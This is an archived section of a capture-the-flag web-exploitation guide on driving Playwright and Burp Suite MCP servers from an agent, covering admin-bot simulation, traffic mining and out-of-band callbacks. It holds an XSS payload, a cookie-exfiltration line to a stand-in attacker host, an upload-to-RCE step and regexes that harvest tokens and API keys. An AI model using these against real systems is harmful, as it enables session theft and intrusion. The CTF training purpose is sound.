# CTF Web - MCP Server Integration (archived sections)

<!-- Moved out of ctf-web/tools-mcp.md by the diet (step 5). Each block below is the pre-diet text of
     one section or line range; reduced sections are archived whole, including the
     lines that stayed in the live file. See DIET_REPORT.md. -->

## Playwright MCP (Browser Automation)

<!-- diet: archive | concept | pre-diet lines 43-48 | Generic what-is/when-to-use prose; file intro already states it -->
Many web challenges require a *real browser*: DOM XSS that only fires after JS
runs, admin-bot simulation, client-side crypto, SPA state, or multi-step flows
behind a login. **Playwright MCP** drives a real Chromium/Firefox/WebKit browser
from the agent using structured accessibility snapshots (no screenshots/vision
needed), so the agent can navigate, click, type, inspect the DOM, read the
console, and watch network traffic.

<!-- diet: archive | tool | pre-diet lines 50-64 | Installation/launch block; tools are preinstalled -->
### Setup

Repository: `https://github.com/microsoft/playwright-mcp` (Apache-2.0, official
Microsoft, tested v0.0.78+).

```bash
# Launch the MCP server (Node.js required); most clients auto-manage this:
npx @playwright/mcp@latest
# Headed browser for admin-bot-style challenges that need a visible page:
npx @playwright/mcp@latest --headless=false
# The browser binary is a SEPARATE download — without it every tool call errors
# with 'Browser "chrome-for-testing" is not installed':
npx @playwright/mcp@latest install-browser chrome-for-testing
```

<!-- diet: archive | concept | pre-diet lines 119-146 | Generic use-the-browser-as-admin-bot prose; tool names/params are in Core Tools -->
### Reproducing the Admin Bot (DOM XSS)

Many XSS challenges have an "admin bot" that visits your URL with the flag in its
cookie. When no bot is provided (or to test locally), Playwright MCP *is* your
bot: navigate to the payload URL as a scripted victim and observe the result.

```text
browser_navigate "https://chall.example.com/?q=<img src=x onerror=...>"
browser_console_messages        # did the payload execute? read console output
browser_network_requests        # did it exfil to your listener?
```

To validate a cookie-stealing payload end to end, set a test flag cookie and
confirm exfiltration to a placeholder collector you control:

```javascript
// browser_evaluate — simulate the victim holding the flag, then verify exfil
// Real challenge cookie is HttpOnly; this only models the non-HttpOnly case.
document.cookie = "flag=flag{test}; path=/";
new Image().src = "https://attacker.com/c?" + document.cookie;
```

**Key insight:** Playwright MCP lets the agent *be* the admin bot — it runs the
page's JavaScript exactly like a victim browser, so DOM-only XSS, framework
gadgets (Angular/Vue sandbox escapes), and mutation-XSS that never appear in raw
HTML become observable. Pair with the payloads in
[client-side.md](client-side.md) and [client-side-advanced.md](client-side-advanced.md).

<!-- diet: reduce | tool | pre-diet lines 147-171 | Keep call cheat-sheet with exact parameters; prose repeats the two-call network point from Core Tools -->
### DOM, Console & Network Inspection

```text
browser_navigate "https://chall.example.com/app"
browser_find text="flag"        # cheapest first pass over the rendered page
browser_snapshot depth=6        # accessibility tree: hidden inputs, roles, refs
browser_evaluate "() => window.__APP_STATE__"   # dump SPA state / client secrets
browser_evaluate "() => [...document.scripts].map(s => s.src)"  # enumerate JS bundles
browser_network_requests static=false           # discover the endpoints...
browser_network_request index=<n> part="response-body"   # ...then read the payload
browser_console_messages level="info" all=true  # source maps, debug leaks, stack traces
```

Client-side challenges frequently hide the answer in JS: a client-side HMAC
secret, a disabled button, a flag assembled in memory. `browser_evaluate` reads
live JS values that never appear in the served HTML — verified: a secret held
only in `window.__APP_STATE__` comes back in one call.

**Key insight:** the network pair surfaces the real API surface (XHR/fetch
endpoints, bearer tokens, WebSocket URLs) that a static `curl` of the HTML misses
because JavaScript issues it after load — but discovery and payload are **two
separate calls**. Listing the requests tells you an endpoint exists; only
`browser_network_request part="response-body"` tells you what it returned. Stopping
at the list is the most common way to walk past the flag.

<!-- diet: reduce | tool | pre-diet lines 172-188 | Keep call sequence (context persists across calls); prose is generic -->
### Authenticated Flows & File Upload

```text
browser_navigate "https://chall.example.com/login"
browser_fill_form               # username/password fields (refs from snapshot)
browser_click <login button ref>
browser_wait_for "Dashboard"    # wait for post-login state
# session cookies now persist in the browser context for subsequent requests
browser_file_upload "/tmp/shell.png"   # drive an upload-to-RCE flow in-browser
```

**Key insight:** Playwright keeps the browser context (cookies, localStorage)
across tool calls, so multi-step authenticated challenges — log in, navigate to a
protected feature, trigger the bug — work without manually re-sending session
headers. This is the browser-side complement to the header/cookie forging in
[auth-and-access.md](auth-and-access.md).

<!-- diet: archive | concept | pre-diet lines 189-208 | Generic when-to-use table; proxy pairing already in file intro -->
### When to Use Playwright MCP vs curl

| Situation | Use |
|-----------|-----|
| Bug needs JavaScript to execute (DOM XSS, SPA, client crypto) | Playwright MCP |
| Simulating the admin bot / a victim browser | Playwright MCP |
| Reading JS-issued API calls, live DOM, or client secrets | Playwright MCP |
| Multi-step authenticated UI flow | Playwright MCP |
| Raw request smuggling, header injection, byte-level payloads | Burp MCP (below) / `curl` |
| Capturing all traffic for later regex mining | Playwright MCP **through** Burp (`--proxy-server`) |
| Fast fuzzing / brute force | `ffuf` / `requests` — faster, no browser overhead |

**Key insight:** Reach for Playwright MCP when the *browser* is part of the
vulnerability (client-side execution, victim simulation). For server-side bugs
where you need control over exact bytes on the wire, the Burp MCP section below
(or `curl`/`requests`) is the right tool — the browser normalizes and re-encodes
requests in ways that defeat smuggling and injection payloads.

---

## Burp Suite MCP (Wire-Level Exploitation)

<!-- diet: archive | concept | pre-diet lines 211-223 | Generic what-is/when-to-use prose -->
Some web challenges are won on the wire: byte-exact requests, HTTP/2 smuggling,
out-of-band (OOB) callbacks for blind SSRF/XXE, or replaying a request a thousand
times with one mutated byte. **Burp Suite's official MCP Server**
([PortSwigger/mcp-server](https://github.com/PortSwigger/mcp-server)) exposes a
running Burp Suite (Community or Pro) to the agent: send raw HTTP/1.1 and HTTP/2
requests through Burp's engine, drive Repeater and Intruder, mine proxy history
captured while a browser drove the app, and get OOB interaction data from Burp
Collaborator — all without leaving the agent loop.

Burp MCP is the *wire-level* complement to Playwright's *browser-level*
automation above. The two pair well: browse the app in the Playwright browser
proxied through Burp, then mine `get_proxy_http_history` for the API surface the
JS exercised.

<!-- diet: reduce | tool | pre-diet lines 225-268 | Installation block goes; keep the two silent-failure traps (tools absent if Burp was down at agent start; SSE endpoint is base URL, /sse 404s) -->
### Setup

Repository: `https://github.com/PortSwigger/mcp-server` (official PortSwigger,
distributed as a Burp extension jar; also on the BApp Store as "MCP Server").

Burp Pro/Community must be running with the extension loaded — the MCP server
lives *inside* Burp, so **nothing works until Burp is up**. If the agent started
while Burp was down, the client marks the server failed and the `mcp__burp__*`
tools never appear; launch Burp *first*, then start (or restart) the agent.

```bash
# 1. Build the extension jar (needs JDK 17+; the proxy jar ships in libs/):
git clone https://github.com/PortSwigger/mcp-server.git
cd mcp-server && ./gradlew embedProxyJar    # -> build/libs/burp-mcp-all.jar

# 2. Launch Burp Suite, then load the jar:
#    Extensions -> Installed -> Add -> Type: Java -> select burp-mcp-all.jar
#    An "MCP" tab appears; confirm the server is Enabled (default 127.0.0.1:9876).
#    Tick 'Automatically reload extensions on startup' so it survives restarts.

# 3. Register with the agent. The SSE endpoint is the BASE URL (root path),
#    NOT /sse — GET /sse returns 404 on current builds:
claude mcp add --transport sse burp http://127.0.0.1:9876
```

Clients that only speak stdio can use the bundled proxy instead of SSE:

```bash
java -jar /path/to/mcp-proxy-all.jar --sse-url http://127.0.0.1:9876
```

Verify without an agent — the handshake is plain SSE + JSON-RPC:

```bash
curl -s -i http://127.0.0.1:9876/sse | head -1   # HTTP/1.1 404 Not Found  <- wrong path
curl -sN http://127.0.0.1:9876/       | head -2   # event: endpoint
                                                  # data: ?sessionId=<uuid>
# then POST {"jsonrpc":"2.0","id":1,"method":"tools/list"} to /?sessionId=<uuid>
```

**Key insight:** the documented `http://127.0.0.1:9876/sse` path 404s on current
builds — the SSE stream is served from the base URL `/`. If the client reports
"failed to connect," drop the `/sse` suffix before debugging anything else.

<!-- diet: reduce | tool | pre-diet lines 499-548 | Keep all behaviour facts; closing key-insight paragraph is restated when-to-use prose -->
### Mining Proxy History

Everything that passes through Burp's **proxy** is queryable — and that word is
load-bearing. Requests you send with `send_http1_request` go through Burp's HTTP
engine, *not* the proxy listener, so **they never appear in proxy history** —
verified: seven `send_http1_request` calls left the history returning
`Reached end of items`, while one `curl -x http://127.0.0.1:8080` showed up
immediately. The
history is only as rich as the traffic a browser or client actually pushed through
port 8080 first. Get traffic in before you mine it:

```bash
# Playwright MCP through Burp's proxy — this is the pairing that makes both useful:
npx @playwright/mcp@latest --proxy-server http://127.0.0.1:8080 --ignore-https-errors
# Anything else: point it at the proxy the usual way
curl -x http://127.0.0.1:8080 -k https://chall.example.com/
export HTTP_PROXY=http://127.0.0.1:8080 HTTPS_PROXY=http://127.0.0.1:8080
```

`--ignore-https-errors` matters: without Burp's CA installed, every HTTPS
navigation fails on a cert error and history stays empty.

Then mine it — remembering `count` and `offset` are **required**:

```text
get_proxy_http_history         count=50 offset=0     # walk the whole history
get_proxy_http_history_regex   count=20 offset=0 regex="Authorization: Bearer [\w.-]+"
get_proxy_http_history_regex   count=20 offset=0 regex="/api/v[0-9]+/[a-z]+"
get_proxy_http_history_regex   count=20 offset=0 regex="flag\{|secret|api[_-]?key"
get_proxy_websocket_history_regex count=50 offset=0 regex="flag|secret|token"
```

Each item comes back as `{"request":"…","response":"…","notes":"…"}` with full raw
headers and bodies in the two strings. The regex is a **Java `Pattern`** matched
against that whole serialized item, so one pattern sweeps headers, bodies, and
URLs at once — verified: `(?i)flag\{` against captured traffic returns the item
whose *response body* held the flag.
Java regex means `\w`, `(?i)`, and lookahead all work; it does *not* mean PCRE
recursion. Page with `offset += count` until you get `Reached end of items`, and
remember each item is cut at 5000 characters.

**Key insight:** the regex variants turn Burp's history into a searchable corpus
— pull every bearer token, session cookie, hidden API path, CSRF token, or
source-map URL the app emitted, without re-issuing a single request. This is the
wire-level analogue of `browser_network_requests`, and strictly better at it: one
call greps request *and* response bodies across all traffic, where Playwright needs
one `browser_network_request` call per endpoint and sees only what that page
issued. Use `(?i)flag\{` as the very first call on any captured session — the
cheapest flag check available.

<!-- diet: reduce | tool | pre-diet lines 549-597 | Keep tool I/O, payloadId/customData limits, polling note; intro and closing prose are generic -->
### Collaborator: Blind SSRF / XXE / OOB

Blind and out-of-band bugs (SSRF with no reflected response, blind XXE, blind
SQLi exfil over DNS/HTTP, deserialization callbacks) need a listener you control.
Burp Collaborator is that listener, and the agent can drive it end to end:

**Pro only** — these two tools are not registered on Community at all.

```text
generate_collaborator_payload
# -> Payload: <31-char-subdomain>.oastify.com     (unique per call)
#    Payload ID: <31-char-subdomain>
#    Collaborator server: oastify.com

# inject the payload into the target (SSRF url=, XXE SYSTEM, DNS exfil, etc.)
send_http1_request ... http://<31-char-subdomain>.oastify.com/x ...

get_collaborator_interactions                    # all interactions
get_collaborator_interactions payloadId="<31-char-subdomain>"
# -> "No interactions detected"  or JSON per hit (type, timestamp, client IP, protocol data)
```

Two arguments the tool list barely hints at, both worth using:

- **`payloadId`** filters interactions to one payload. Generate a *separate*
  payload per injection point, then poll each ID — the hit tells you **which**
  parameter is vulnerable without a second round of testing. Without the filter
  you get every interaction and have to correlate by hand.
- **`customData`** bakes a label into the payload subdomain, so the callback
  itself identifies the injection point. **Hard limit: ≤16 alphanumeric
  characters** — verified, `"sqli-param-id"` is rejected for the hyphens with
  `Length of custom data must not exceed 16 alphanumeric characters`. Use short
  alnum tags like `xxe1`, `hdr2`, `ssrfurl`.

Collaborator catches **DNS, HTTP and SMTP**. The DNS channel is the important one:
it fires even when all egress HTTP is blocked, and a Java/PHP target that merely
*resolves* your hostname has already proven the SSRF. `No interactions detected`
is normal for the first few seconds — poll again before declaring a payload dead.

**Key insight:** `get_collaborator_interactions` closes the loop on bugs with no
in-band signal — if the DNS lookup or HTTP callback lands, the vulnerability is
confirmed and the subdomain/path/body of the interaction often carries exfil'd
data (hostnames, file contents, query results one character at a time). One
payload per injection point plus `payloadId` polling turns "something is
vulnerable" into "*this parameter* is vulnerable" in a single pass. Pair with the
SSRF and XXE notes in [server-side.md](server-side.md) and
[server-side-2.md](server-side-2.md). On Community, substitute `interactsh-client`
or your own DNS/HTTP listener.

<!-- diet: reduce | tool | pre-diet lines 598-629 | Keep traps (read-only scanner, characterSet literal alphabet, intercept state); closing prose is generic -->
### Scanner, Encoding & Utilities

```text
get_scanner_issues count=20 offset=0     # Pro: READ issues that already exist
url_encode / url_decode                  # Burp's own encoders, no shelling out
base64_encode / base64_decode            # unwrap tokens, cookies, JWT segments
generate_random_string                   # cache-buster / unique marker values
```

`get_scanner_issues` is **read-only, and there is no MCP tool to start a scan.**
On a fresh project it returns `Reached end of items`. In practice what shows up is
Burp's *passive* findings on traffic that already crossed the proxy, so it is only
useful after you have browsed the app through port 8080 — and an active scan still
needs a human to right-click → Scan.

`generate_random_string(length, characterSet)` — **`characterSet` is a literal
alphabet, not an enum name.** Verified: `characterSet="HEX"` returns
`XHHEHXXXEEXEHHHXXHEX` (drawn from the letters H, E, X), not hex digits. Pass the
actual characters: `"0123456789abcdef"` → `f47a80c30a807ee9cdd6`.

`set_proxy_intercept_state(intercepting=false)` is worth calling **defensively at
the start of a session**: if intercept was left on, every proxied request stalls in
the Intercept tab and both Playwright and the app appear to hang.
`set_task_execution_engine_state(running=false)` pauses Burp's background tasks —
useful to stop crawl/scan traffic from touching a fragile or rate-limited challenge
while you work by hand.

**Key insight:** the encode/decode helpers keep JWT, cookie, and payload
transforms inside the agent loop, but do not oversell the scanner — over MCP it is
a passive-findings reader, not an "point it at the target" button. Real triage
comes from proxy-history regex mining plus targeted `send_http1_request` probes.

<!-- diet: reduce | tool | pre-diet lines 630-653 | Keep ordered call list; closing paragraph is generic -->
### Fast Path: Zero to Flag

Order the calls so each one either yields the flag or narrows the surface:

```text
1. set_proxy_intercept_state intercepting=false        # clear a stale intercept
2. Browse the app through Burp (Playwright MCP with --proxy-server, or curl -x)
3. get_proxy_http_history_regex regex="(?i)flag\{"     # free win check
4. get_proxy_http_history_regex regex="(?i)set-cookie|authorization|api[_-]?key|csrf"
5. get_proxy_http_history_regex regex="/api/|\.js(\?|$)|graphql"   # map the surface
6. send_http1_request on the interesting endpoints — payloads, auth bypass, IDOR
7. Blind/no-reflection bug? generate_collaborator_payload per injection point,
   inject, then get_collaborator_interactions payloadId=<id>
8. Need volume? ffuf or a send_http1_request loop — NOT send_to_intruder
```

**Key insight:** steps 3–5 are three cheap calls that read *traffic you already
have* and frequently hand you the flag, a session cookie, or the one undocumented
endpoint the challenge hinges on — do them before writing a single payload. The
expensive, creative work (step 6 onward) should only ever run against a surface
history has already mapped.

---

<!-- diet: archive | concept | pre-diet lines 654-677 | When-to-use table and summary restate limits already stated in the kept sections -->
## When to Use Burp MCP vs curl vs Playwright MCP

| Situation | Use |
|-----------|-----|
| CL.TE/TE.CL smuggling, obs-fold/duplicate headers, chunk games | Burp MCP (`send_http1_request`) |
| Host header injection / vhost brute (socket ≠ `Host:`) | Burp MCP (target triple) |
| H2.CL/H2.TE smuggling, pseudo-header or CRLF-in-value injection | Burp MCP (`send_http2_request`) |
| Blind/OOB bug needing a callback listener (SSRF, XXE, DNS exfil) | Burp MCP Collaborator (**Pro only**) |
| Mining tokens/endpoints from traffic already captured | Burp MCP (proxy history regex) |
| **Bare-LF / lone-CR header desync** | raw socket / `pwntools` — normalized away by MCP |
| **Duplicate or uppercase HTTP/2 headers** | raw H2 client — maps can't express it |
| Bug needs JavaScript to execute (DOM XSS, SPA, client crypto) | Playwright MCP |
| Simulating the admin bot / a victim browser | Playwright MCP |
| Wordlist fuzzing, brute force, high request volume | `ffuf` / `requests` — **not** `send_to_intruder` |
| Quick one-off request, scripting, tight CI loops | `curl` / `requests` |

**Key insight:** Burp MCP owns the *wire* (header-level control, OOB callbacks,
captured traffic), Playwright MCP owns the *browser* (JS execution, victim
simulation), and `curl`/`requests`/`ffuf` stay best for fast one-offs, scripted
loops, and volume. Know the two hard edges: Burp MCP normalizes CR/LF in the
request **prelude**, and it cannot *run* Intruder or start a scan — for those,
drop to raw sockets and `ffuf` respectively. Most multi-stage web challenges use
both servers: browse through Burp with `--proxy-server`, mine history for the API
surface, then attack those endpoints byte-by-byte.
